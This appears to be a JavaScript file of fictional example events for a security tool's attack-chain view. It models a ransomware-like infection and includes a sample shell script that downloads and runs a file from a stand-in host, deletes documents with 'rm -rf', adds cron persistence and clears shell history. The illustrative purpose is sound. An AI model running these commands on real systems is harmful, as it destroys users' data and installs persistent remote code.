// Harmless built-in examples for the causal page. They are made up to show how a chain looks; they are not
// telemetry from a real machine and say so wherever they are shown.
const at = seconds => new Date(Date.UTC(2026, 11, 21, 10, 0, seconds)).toISOString();

export const EXAMPLE_EVENTS = [
  { id: 'ex-01', type: 'process_start', time: at(0), host: 'example', process: { pid: 100, ppid: 1, image: '/usr/bin/thunderbird' }, parent: { image: '/sbin/init' } },
  { id: 'ex-02', type: 'process_start', time: at(5), host: 'example', process: { pid: 200, ppid: 100, image: '/bin/bash', cmdline: "bash -c 'curl -so /tmp/.cache/upd ...'" }, parent: { image: '/usr/bin/thunderbird' } },
  { id: 'ex-03', type: 'net_connect', time: at(6), host: 'example', process: { pid: 200 }, net: { dst_ip: '45.33.32.156', dst_port: 443 } },
  { id: 'ex-04', type: 'file_create', time: at(7), host: 'example', process: { pid: 200 }, file: { path: '/tmp/.cache/upd' } },
  { id: 'ex-05', type: 'file_chmod', time: at(8), host: 'example', process: { pid: 200 }, file: { path: '/tmp/.cache/upd' } },
  { id: 'ex-06', type: 'process_start', time: at(9), host: 'example', process: { pid: 300, ppid: 200, image: '/tmp/.cache/upd' }, parent: { image: '/bin/bash' } },
  { id: 'ex-07', type: 'file_write', time: at(10), host: 'example', process: { pid: 300 }, file: { path: '/home/user/.config/autostart/upd.desktop' } },
  ...Array.from({ length: 24 }, (_, i) => ({ id: `ex-r${String(i).padStart(2, '0')}`, type: 'file_rename', time: at(11 + i), host: 'example',
    process: { pid: 300 }, file: { path: `/home/user/Documents/report-${i}.docx`, new_path: `/home/user/Documents/report-${i}.docx.locked` } })),
  { id: 'ex-99', type: 'file_write', time: at(40), host: 'example', file: { path: '/var/log/syslog' } },
];

export const EXAMPLE_SCRIPT = `#!/bin/sh
curl -o /tmp/k https://example.invalid/k
chmod +x /tmp/k
rm -rf ~/Documents/*
echo '@reboot /tmp/k' > /etc/cron.d/k
python3 helper.py
history -c`;

export const EXAMPLE_LISTING = Array.from({ length: 25 }, (_, i) => `/home/user/Documents/report-${i}.docx`).join('\n');
